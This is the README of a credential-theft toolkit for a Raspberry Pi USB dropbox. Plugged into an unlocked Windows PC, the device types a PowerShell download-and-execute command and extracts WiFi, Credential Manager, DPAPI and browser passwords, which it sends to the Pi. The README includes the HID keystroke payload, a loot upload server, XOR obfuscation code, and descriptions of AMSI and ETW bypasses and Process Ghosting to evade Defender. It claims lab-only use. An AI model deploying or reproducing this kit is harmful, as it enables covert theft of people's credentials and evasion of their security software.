# zorua-kit

> [Leer en español (README.es.md)](README.es.md)

USB dropbox credential extraction toolkit for P4wnP1 (Raspberry Pi Zero 2W).
Authorized use only: lab environments, own devices, OSCP, CTF.

---

## What it does

When you plug the Pi into a Windows PC with an unlocked session, it automatically runs a PowerShell script (via HID keyboard emulation) that extracts credentials from 6 different sources and exfiltrates them to the Pi over HTTP. All in under 30 seconds, no user interaction required.

### Extraction vectors

| # | Vector | What it extracts | Requires admin |
|---|--------|-----------------|----------------|
| V1 | WiFi (netsh) | Saved WiFi passwords in cleartext | No |
| V2 | Credential Manager (cmdkey) | Target + username (passwords via LaZagne) | No |
| V3 | Vault DPAPI | DPAPI blobs (offline decryption with master keys) | No |
| V4 | LaZagne (svcdata.exe) | Firefox, Credman passwords, OpenSSH, PuTTY, etc. | No |
| V5 | ChromElevator (bcopts_x64.exe) | Brave, Chrome, Edge (App-Bound Encryption bypass) | No |
| V6 | Unified summary | `<HOSTNAME>_resumen.txt` with everything formatted | - |

### Defender evasion

| Component | Technique |
|-----------|-----------|
| PowerShell (dropbox.ps1) | AMSI bypass (obfuscated `amsiInitFailed` reflection) |
| LaZagne (svcdata.exe) | ETW bypass (`EtwEventWrite` patched to `ret`) + ephemeral execution (XOR decrypt → write temp → execute → delete) |
| ChromElevator (bcopts_x64.exe) | Process Ghosting (create temp → delete-pending → write PE → NtCreateSection → NtCreateProcessEx from orphan section) |

Defender detects both executables (`Bearfoos.B!ml`, `Commando.B!ml` via ML; `PSWDump.MX!MTB` via signature). Folder exclusions do NOT work against ML detection. The evasion techniques prevent Defender from seeing execution in real time.

---

## Repository structure

```
zorua-kit/
  setup.ps1              Build + encrypt + deploy script (the one you run)
  README.md              This file
  README.es.md           Spanish version
  lazagne/
    laZagne.py           LaZagne entry point
    lazagne/             Full Python package (with fixes)
  build/
    svcdata.spec         PyInstaller config (68+ hidden imports, --noconsole)
  deploy/
    dropbox.ps1          HID script executed on the target
  chromelevator/
    README.md            ChromElevator info (executables NOT in the repo)
```

---

## Prerequisites

### On your PC (where you compile)

1. **Python 3.11+** (tested with 3.13) with pip
2. **PyInstaller**: `pip install pyinstaller`
3. **pyasn1**: `pip install pyasn1`
4. **Git** (to clone the repo)
5. **Defender**: you need to "Allow on device" for `svcdata.exe` the first time you compile, or Defender will delete it. Go to Windows Security → Virus & threat protection → Protection history → find the detection → Allow on device.

### On the Raspberry Pi (P4wnP1)

The Pi must be configured BEFORE running `setup.ps1`. These steps are done once:

#### 1. Install P4wnP1 ALOA

Follow the official instructions: https://github.com/RoganDawes/P4wnP1_aloa
The Pi needs an SD card with the P4wnP1 image flashed.

#### 2. Configure USB networking

P4wnP1 creates an ethernet interface over USB. Default config:
- Pi: `172.16.0.1`
- PC: gets IP via DHCP from `172.16.0.0/24` range

Verify with `ping 172.16.0.1` after plugging in.

#### 3. Create user on the Pi

```bash
# Connect via SSH (default user: root/toor on P4wnP1)
ssh root@172.16.0.1

# Create the user the toolkit will use
useradd -m -s /bin/bash zorua
passwd zorua
# Create directories
mkdir -p /home/zorua/loot
chown -R zorua:zorua /home/zorua/loot
```

> If you prefer a different username, change `-PiUser` when running setup.ps1.

#### 4. Upload server (`upload_server.py`)

This Python script receives exfiltrated files via HTTP POST on port 8080.
Create `/home/zorua/upload_server.py`:

```python
#!/usr/bin/env python3
import os, http.server

UPLOAD_DIR = '/tmp/uploads'
os.makedirs(UPLOAD_DIR, exist_ok=True)

class Handler(http.server.BaseHTTPRequestHandler):
    def do_POST(self):
        length = int(self.headers.get('Content-Length', 0))
        fname = self.headers.get('X-Filename', 'unknown')
        data = self.rfile.read(length)
        path = os.path.join(UPLOAD_DIR, fname)
        with open(path, 'wb') as f:
            f.write(data)
        # Also copy to loot/
        loot = '/home/zorua/loot'
        os.makedirs(loot, exist_ok=True)
        with open(os.path.join(loot, fname), 'wb') as f:
            f.write(data)
        self.send_response(200)
        self.end_headers()
        self.wfile.write(b'OK')
    def log_message(self, *a): pass

http.server.HTTPServer(('0.0.0.0', 8080), Handler).serve_forever()
```

#### 5. File server (port 8081)

Serves encrypted binaries and the script for the target to download.
Create `/home/zorua/file_server.sh`:

```bash
#!/bin/bash
cd /home/zorua/loot
python3 -m http.server 8081
```

```bash
chmod +x /home/zorua/file_server.sh
```

#### 6. Systemd services (auto-start on boot)

Create `/etc/systemd/system/loot-upload.service`:

```ini
[Unit]
Description=Loot upload server
After=network.target

[Service]
Type=simple
User=zorua
ExecStart=/usr/bin/python3 /home/zorua/upload_server.py
Restart=always
RestartSec=3

[Install]
WantedBy=multi-user.target
```

Create `/etc/systemd/system/loot-fileserver.service`:

```ini
[Unit]
Description=Loot file server
After=network.target

[Service]
Type=simple
User=zorua
WorkingDirectory=/home/zorua/loot
ExecStart=/usr/bin/python3 -m http.server 8081
Restart=always
RestartSec=3

[Install]
WantedBy=multi-user.target
```

```bash
systemctl daemon-reload
systemctl enable loot-upload loot-fileserver
systemctl start loot-upload loot-fileserver
```

Verify:
```bash
curl -s http://localhost:8080  # should return 405 (Method Not Allowed, POST only)
curl -s http://localhost:8081  # directory listing of /home/zorua/loot/
```

#### 7. ChromElevator (separate binary)

ChromElevator (xaitax v0.20.0) is NOT in the repo because Defender detects it even as a compressed .exe file.

You need to:
1. Compile from source: https://github.com/xaitax/Chrome-App-Bound-Encryption-Decryption
   - Visual Studio 2019+ with Windows SDK 19041
   - Compile in Release x64
2. XOR encrypt with the same key as LaZagne:
   ```powershell
   $key = [byte[]]@(0x4D,0x53,0x42,0x43,0x4F,0x50,0x54,0x53)
   $raw = [System.IO.File]::ReadAllBytes("bcopts_x64.exe")
   $enc = [byte[]]::new($raw.Length)
   for ($i = 0; $i -lt $raw.Length; $i++) { $enc[$i] = $raw[$i] -bxor $key[$i % $key.Length] }
   [System.IO.File]::WriteAllBytes("bcopts.bin", $enc)
   ```
3. Upload `bcopts.bin` to the Pi at `/home/zorua/loot/`

#### 8. Configure P4wnP1 (HID + Reflexes)

From the P4wnP1 web interface (`http://172.16.0.1:8000`):

**HIDScript** — create `dropbox_auto.js`:
```javascript
// Wait for the PC to recognize the USB keyboard
delay(3000);

// Open Run dialog
press("GUI r");
delay(500);

// Execute PowerShell with the payload
type("powershell -ep bypass -w min -c \"IEX((New-Object Net.WebClient).DownloadString('http://172.16.0.1:8081/dropbox.ps1'))\"");
delay(200);
press("ENTER");
```

**Reflex** — in the `startup` Reflex set:
- Trigger: `device finishes booting`
- Action: `run HIDScript dropbox_auto.js`

**Loadout** — the boot loadout must use:
- USB: HID keyboard + RNDIS ethernet
- Network: DHCP server on USB interface
- Reflex set: `startup`

---

## Usage: build and deploy

### Option A: setup.ps1 (automated)

```powershell
git clone https://github.com/DBarrado16/zorua-kit.git
cd zorua-kit

# All in one shot: compile + encrypt + upload to Pi
.\setup.ps1

# Or with custom parameters:
.\setup.ps1 -PiHost "172.16.0.1" -PiUser "zorua" -PiLootDir "/home/zorua/loot"

# Compile and encrypt only (no upload):
.\setup.ps1 -SkipUpload

# Upload only (you already have the .bin):
.\setup.ps1 -SkipCompile
```

The script does:
1. Removes debug logging from mozilla.py (if present)
2. Compiles LaZagne with PyInstaller (`--noconsole`, 68+ hidden imports)
3. XOR encrypts the exe → `svcdata.bin`
4. Updates paths in dropbox.ps1 (replaces `/home/doro/` with `/home/zorua/`)
5. Uploads `svcdata.bin` and `dropbox.ps1` to the Pi via HTTP
6. Moves files to `/home/zorua/loot/` via SSH

### Option B: manual (step by step)

See "Compile LaZagne to exe" and "XOR encrypt and upload to Pi" sections below.

---

## Compile LaZagne to exe (manual)

```powershell
cd zorua-kit

# Create venv and install dependencies
python -m venv lazagne\venv
.\lazagne\venv\Scripts\Activate.ps1
pip install pyinstaller pyasn1 pywin32

# Compile
cd build
pyinstaller --clean --noconfirm svcdata.spec

# Output: build/dist/svcdata.exe (~13 MB)
```

## XOR encrypt (manual)

Key: `MSBCOPTS` = `0x4D,0x53,0x42,0x43,0x4F,0x50,0x54,0x53`

```powershell
$key = [byte[]]@(0x4D,0x53,0x42,0x43,0x4F,0x50,0x54,0x53)
$raw = [System.IO.File]::ReadAllBytes("build\dist\svcdata.exe")
$enc = [byte[]]::new($raw.Length)
for ($i = 0; $i -lt $raw.Length; $i++) { $enc[$i] = $raw[$i] -bxor $key[$i % $key.Length] }
[System.IO.File]::WriteAllBytes("svcdata.bin", $enc)
```

## Upload to Pi (manual)

```powershell
# Via HTTP (Pi must have upload_server.py running)
Invoke-RestMethod -Uri "http://172.16.0.1:8080/upload" -Method Post -InFile "svcdata.bin" -ContentType "application/octet-stream" -Headers @{"X-Filename"="svcdata.bin"}

# Move on the Pi
ssh zorua@172.16.0.1 "cp /tmp/uploads/svcdata.bin /home/zorua/loot/svcdata.bin"
```

---

## Fixes over upstream LaZagne

### 1. AES-256-CBC for Firefox 128+
**File**: `lazagne/lazagne/softwares/browsers/mozilla.py`

Firefox 128+ encrypts logins.json with AES-256-CBC (OID `2.16.840.1.101.3.4.1.42`) instead of 3DES-CBC. key4.db produces 32-byte keys.

- `get_key()`: iterates ALL nssPrivate rows (Firefox stores both old 3DES key AND new AES key), filters by CKA_ID, yields without truncating
- `decrypt()`: detects AES vs 3DES by `len(iv)==16`, uses `AESModeOfOperationCBC(key[:32], iv)`
- `remove_padding()`: hardened PKCS#7 validation

### 2. Direct Mozilla import
**File**: `lazagne/lazagne/softwares/browsers/firefox_browsers.py`

Changed `soft_import` (which uses `importlib.import_module()`) to direct import. PyInstaller cannot trace dynamic imports, so without this Firefox does NOT get included in the compiled exe.

### 3. MD4 fallback for Python 3.13
**File**: `lazagne/lazagne/config/DPAPI/masterkey.py`

Python 3.13 / OpenSSL 3.x removed MD4 from hashlib. `_md4(data)` function implements pure Python MD4 (RFC 1320) as fallback.

### 4. Debug logging (development only)
**File**: `lazagne/lazagne/softwares/browsers/mozilla.py`

`_dbg_log()` writes to `%TEMP%\moz_debug.log`. Only for diagnosing issues in the compiled exe. **setup.ps1 removes it automatically before compiling**. If you compile manually, delete it yourself.

---

## Pi infrastructure

```
/home/zorua/
  upload_server.py       Receives files via POST on :8080
  loot/
    dropbox.ps1          PowerShell script (6 vectors)
    svcdata.bin          LaZagne exe XOR encrypted
    bcopts.bin           ChromElevator exe XOR encrypted
    <HOSTNAME>_*.txt     Exfiltrated loot (one prefix per PC)
    <HOSTNAME>_resumen.txt  Formatted summary with everything

Systemd services:
  loot-upload.service    → upload_server.py :8080 (Restart=always)
  loot-fileserver.service → python3 -m http.server 8081 (Restart=always)
```

---

## How it works (full flow)

1. **Plug the Pi** into a Windows PC with an unlocked session
2. P4wnP1 boots → Reflex `device finishes booting` → launches HIDScript
3. HIDScript emulates keyboard: `Win+R` → `powershell -ep bypass -w min -c "IEX(...)"`
4. PowerShell downloads `dropbox.ps1` from `http://172.16.0.1:8081/dropbox.ps1`
5. dropbox.ps1 runs the 6 vectors in sequence:
   - V1: `netsh wlan export` (WiFi in cleartext)
   - V2: `cmdkey /list` + `vaultcmd` (Credman + Vault)
   - V3: DPAPI Vault blobs
   - V4: XOR decrypt `svcdata.bin` → write temp exe → patch ETW → execute → parse JSON → delete exe
   - V5: XOR decrypt `bcopts.bin` → Process Ghosting → ChromElevator extracts Brave/Chrome/Edge → parse JSON
   - V6: Generates `<HOSTNAME>_resumen.txt` with everything formatted
6. Each result is uploaded via HTTP POST to the Pi (port 8080)
7. SHA256 deduplication: plugging in again with no changes generates `_resumen_nochange.txt`
8. **Unplug the Pi**. All loot is in `/home/zorua/loot/`

---

## Troubleshooting

| Problem | Solution |
|---------|----------|
| `svcdata.exe` not generated | Check you have Python, PyInstaller and pyasn1 installed |
| Defender deletes the exe on compile | Windows Security → Protection history → Allow on device |
| Pi not responding at 172.16.0.1 | Check RNDIS driver is installed (Windows should do it automatically) |
| Upload fails (HTTP timeout) | Verify `systemctl status loot-upload` on the Pi |
| SSH won't connect | Key auth may fail; use password or HTTP |
| Firefox missing from output | Make sure exe was compiled with hidden imports (use svcdata.spec) |
| ChromElevator returns no data | Needs `--kill` to close browsers with locked SQLite |
| LaZagne MD4 crash | Normal for DPAPI; MD4 fallback handles it. Other modules continue |
| Summary is empty | Check that `svcdata.bin` and `bcopts.bin` are in `/home/zorua/loot/` |

---

## Security notes

- **Authorized use only**: own lab, OSCP, CTF. Do not use against systems without explicit permission.
- **Defender**: evasion techniques are for lab environments. In a real pentest, check the rules of engagement.
- **Lab credentials**: extracted passwords are from your own test machines. Do not store real third-party credentials.
- **XOR key**: `MSBCOPTS` is not strong encryption, just obfuscation to avoid static signatures on disk.
